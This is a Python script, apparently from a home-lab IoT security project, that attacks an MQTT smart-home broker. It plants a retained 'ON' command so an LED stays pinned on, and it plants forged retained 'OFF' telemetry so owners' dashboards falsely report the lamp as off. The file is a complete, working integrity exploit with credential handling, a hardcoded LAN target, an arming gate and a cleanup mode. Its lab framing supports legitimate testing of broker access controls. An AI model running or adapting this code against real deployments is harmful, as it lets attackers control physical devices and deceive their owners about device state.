#!/usr/bin/env python3
"""led_state_desync.py — LAB USE ONLY. attack3 (integrity), state-desync illusion (C).

Composition of two integrity gaps, with NO firmware change and NO owner credentials:

  1. Ungated RETAIN on a command topic. A convenience grant lets household-guest
     publish smarthome/led/actions (scripts/dynsec-bootstrap.sh), and the broker has
     retain_available default-true + persistence true
     (infrastructure/raspberry-pi/mosquitto/configs/config_no_identity_binding/mosquitto.conf).
     So a guest plants a
     RETAINED "ON". The LED re-subscribes to led/actions on every (re)connect
     (firmware/esp32-clients/src/mqtt_service.cpp) and the broker replays the retained
     ON, so the lamp is pinned physically ON and the owner's later OFF does not survive
     the next reconnect.

  2. Forged telemetry. The LED publishes led/info NON-retained (PubSubClient 2-arg
     publish in firmware/esp32-clients/src/mqtt_service.cpp), so the retained slot on
     led/info is attacker-controllable. With a compromised led-device credential the
     attacker plants a RETAINED led/info {"state":"OFF"}; every household-viewer/owner
     dashboard that (re)connects is served the lie "OFF" while the lamp is ON.

Net illusion: the lamp is physically ON, the app reads OFF, and OFF won't stick.

Attacker model (no owner): a compromised GUEST account that holds the led/actions
convenience grant, PLUS a compromised LED-DEVICE credential. On-LAN, TLS to 8883, holds
the public CA; not admin, no firmware/physical access. See scripts/integrity/MODEL.md.

Honest limitations:
  - The attacker can WRITE led/info but neither guest nor led-device may SUBSCRIBE it,
    so the lie cannot be read back in-band; confirm it on a viewer/owner dashboard or by
    looking at the lamp. --verify confirms only the retained-ON half (led-device MAY
    subscribe led/actions and see the broker replay the retained command).
  - A live, already-connected dashboard is corrected to the truth whenever the LED emits
    a led/info event (its next reconnect, or anyone toggling it). The lie is durable for
    the retained slot served to NEW connections. The plants are ordered lie-last so the
    most recent live message on led/info is also the lie.
  - MQTT 3.1.1 cannot confirm publish/retain authorization client-side.

Safety: planting requires --arm. --cleanup clears BOTH retained slots (zero-length
retained publishes) and is the remediation/undo — run it when done. Cleanup does not
actuate the lamp; send a normal OFF afterwards if you also want it dark.

Credentials (never stored):
  guest      : $MQTT_GUEST_PASSWORD                      (or prompted)
  led-device : $MQTT_LED_USERNAME + $MQTT_LED_PASSWORD   (or prompted)

Usage:
  MQTT_GUEST_PASSWORD=... MQTT_LED_USERNAME=... MQTT_LED_PASSWORD=... \
      python3 led_state_desync.py --arm [--verify]
  ... python3 led_state_desync.py --cleanup        # clear both retained slots
"""

from __future__ import annotations

import argparse
import getpass
import os
import ssl
import sys
import threading
from datetime import datetime

import paho.mqtt.client as mqtt

# ── CONFIG ──────────────────────────────────────────────────────────────
BROKER_IP: str = "192.168.0.16"
HOSTNAME: str = "pi5mqttserver.local"   # cert SAN covers this name and the IP
PORT: int = 8883
CA_FILE: str = os.path.expanduser("~/mqtt-ca/ca.crt")

GUEST_USER: str = "guest"

ACTIONS_TOPIC: str = "smarthome/led/actions"   # guest plants a retained ON here
INFO_TOPIC: str = "smarthome/led/info"         # led-device plants a retained OFF here

ON_PAYLOAD: str = "ON"
# A believable led/info "off" report (matches firmware/esp32-clients/src/devices/led.cpp).
LIE_PAYLOAD: str = '{"event":"off","state":"OFF"}'

QOS: int = 1
CONNECT_TIMEOUT: int = 10
PUB_TIMEOUT: int = 5
VERIFY_TIMEOUT: int = 5


def guest_password() -> str:
    return os.environ.get("MQTT_GUEST_PASSWORD") or \
        getpass.getpass(f"MQTT password for '{GUEST_USER}': ")


def led_username() -> str:
    return os.environ.get("MQTT_LED_USERNAME") or \
        input("MQTT username for the LED device: ").strip()


def led_password(user: str) -> str:
    return os.environ.get("MQTT_LED_PASSWORD") or \
        getpass.getpass(f"MQTT password for '{user}': ")


def make_client(cid: str, user: str, password: str) -> mqtt.Client:
    """paho MQTT 3.1.1 client with TLS + auth."""
    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2,
                    client_id=cid, clean_session=True,
                    reconnect_on_failure=False)
    c.username_pw_set(user, password)
    c.tls_set(ca_certs=CA_FILE, cert_reqs=ssl.CERT_REQUIRED)
    return c


def connect_authed(cid: str, user: str, password: str, label: str) -> mqtt.Client | None:
    """Connect + wait for a successful CONNACK, or return None on failure."""
    state: dict[str, object] = {"conn": None}
    ev = threading.Event()

    def on_connect(client, userdata, flags, reason_code, properties):
        state["conn"] = reason_code
        ev.set()

    c = make_client(cid, user, password)
    c.on_connect = on_connect
    try:
        c.connect(HOSTNAME, PORT, keepalive=60)
    except Exception as e:
        print(f"[{label}] FAILED to connect: {type(e).__name__}: {e}",
              file=sys.stderr, flush=True)
        return None
    c.loop_start()
    if not ev.wait(CONNECT_TIMEOUT):
        print(f"[{label}] no CONNACK within {CONNECT_TIMEOUT}s", file=sys.stderr, flush=True)
        _teardown(c)
        return None
    rc = state["conn"]
    if rc.is_failure:  # type: ignore[union-attr]
        print(f"[{label}] authentication REFUSED: {rc}", file=sys.stderr, flush=True)
        _teardown(c)
        return None
    print(f"[{label}] authenticated OK ({rc}).", file=sys.stderr, flush=True)
    return c


def _teardown(c: mqtt.Client | None) -> None:
    if c is None:
        return
    try:
        c.loop_stop()
        c.disconnect()
    except Exception:
        pass


def publish_retained(c: mqtt.Client, topic: str, payload: str | None, label: str) -> bool:
    """payload=None sends a zero-length retained publish (clears the retained slot)."""
    info = c.publish(topic, payload=payload, qos=QOS, retain=True)
    try:
        info.wait_for_publish(timeout=PUB_TIMEOUT)
        ok = info.is_published()
    except Exception:
        ok = False
    verb = "cleared" if payload is None else "sent"
    print(f"[{label}] retained publish to {topic} {verb if ok else 'NOT confirmed'}.",
          file=sys.stderr, flush=True)
    return ok


# ── VERIFY (led-device may subscribe led/actions and see the retained ON) ──
def verify_retained_on(led_user: str, led_pw: str) -> int:
    seen = {"retained_on": False, "got": threading.Event()}

    def on_message(client, userdata, msg):
        ts = datetime.now().strftime("%H:%M:%S")
        payload = msg.payload.decode("utf-8", "replace")
        print(f"{ts}  {msg.topic}: {payload!r} (retain={int(msg.retain)})",
              file=sys.stderr, flush=True)
        if msg.retain and payload == ON_PAYLOAD:
            seen["retained_on"] = True
            seen["got"].set()

    c = connect_authed("verify", led_user, led_pw, "verify")
    if c is None:
        return 1
    c.on_message = on_message
    c.subscribe(ACTIONS_TOPIC, qos=QOS)  # fresh subscribe -> broker replays retained msg
    seen["got"].wait(VERIFY_TIMEOUT)
    _teardown(c)
    if seen["retained_on"]:
        print(f"[verify] CONFIRMED: broker replays a RETAINED {ON_PAYLOAD!r} on "
              f"{ACTIONS_TOPIC}. The lamp re-arms to ON on every device reconnect.",
              file=sys.stderr, flush=True)
        return 0
    print(f"[verify] no retained {ON_PAYLOAD!r} seen on {ACTIONS_TOPIC} within "
          f"{VERIFY_TIMEOUT}s (plant may have failed or been cleared).",
          file=sys.stderr, flush=True)
    return 1


# ── MAIN ────────────────────────────────────────────────────────────────
def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        description="attack3 integrity: LED state-desync illusion (retained ON + forged retained OFF)")
    p.add_argument("--arm", action="store_true",
                   help="authorize planting the retained command + forged state (safety gate)")
    p.add_argument("--cleanup", action="store_true",
                   help="clear BOTH retained slots (remediation/undo); no --arm needed")
    p.add_argument("--verify", action="store_true",
                   help="after planting, reconnect as led-device and confirm the retained ON replay")
    return p.parse_args()


def main() -> int:
    args = parse_args()

    action = "CLEANUP (clear both retained slots)" if args.cleanup \
        else "PLANT (retained ON on actions + forged retained OFF on info)"
    print("=" * 64, file=sys.stderr, flush=True)
    print(" attack3/integrity — LED state-desync illusion (C)", file=sys.stderr, flush=True)
    print(f" Target : {BROKER_IP} (as {HOSTNAME})", file=sys.stderr, flush=True)
    print(f" Action : {action}", file=sys.stderr, flush=True)
    print(f"          guest -> {ACTIONS_TOPIC}   led-device -> {INFO_TOPIC}",
          file=sys.stderr, flush=True)
    print("=" * 64, file=sys.stderr, flush=True)

    if not args.cleanup and not args.arm:
        print("[refused] this pins the lamp ON and makes every dashboard read OFF, "
              "surviving reboots; re-run with --arm (and --cleanup to undo).",
              file=sys.stderr, flush=True)
        return 2

    # Both halves need their own identity. Gather creds up front.
    g_pw = guest_password()
    l_user = led_username()
    l_pw = led_password(l_user)

    guest = connect_authed("", GUEST_USER, g_pw, "guest")
    led = connect_authed("", l_user, l_pw, "led-device")
    if guest is None or led is None:
        print("[ABORT] Fix network / cert / credentials / ACLs "
              "(guest needs the led/actions grant; see scripts/dynsec-bootstrap.sh).",
              file=sys.stderr, flush=True)
        _teardown(guest)
        _teardown(led)
        return 1

    if args.cleanup:
        publish_retained(guest, ACTIONS_TOPIC, None, "cleanup/actions")
        publish_retained(led, INFO_TOPIC, None, "cleanup/info")
        print("[cleanup] both retained slots cleared. The lamp keeps its current "
              "physical state — send a normal OFF if you also want it dark.",
              file=sys.stderr, flush=True)
        _teardown(guest)
        _teardown(led)
        return 0

    print("[WARNING] planting: the lamp will be driven ON now and on every reconnect, "
          "while led/info reports OFF. Undo with --cleanup.", file=sys.stderr, flush=True)

    # Order matters: plant ON first (device turns on, emits a real led/info ON to any
    # live dashboard), then plant the forged OFF last so the lie is the most recent
    # message live subscribers see, and the retained slot served to new ones.
    on_ok = publish_retained(guest, ACTIONS_TOPIC, ON_PAYLOAD, "plant/actions")
    lie_ok = publish_retained(led, INFO_TOPIC, LIE_PAYLOAD, "plant/info")

    if on_ok and lie_ok:
        print("[plant] done. Lamp pinned ON (retained command), led/info forced to OFF "
              "(retained telemetry). Persists across device + broker restarts.",
              file=sys.stderr, flush=True)
    else:
        print("[plant] one or both publishes were not confirmed (MQTT 3.1.1 cannot "
              "confirm publish/retain authorization client-side).", file=sys.stderr, flush=True)

    _teardown(guest)
    _teardown(led)

    if args.verify:
        print("[verify] reconnecting as led-device to confirm the retained ON replay...",
              file=sys.stderr, flush=True)
        return verify_retained_on(l_user, l_pw)
    return 0


if __name__ == "__main__":
    sys.exit(main())
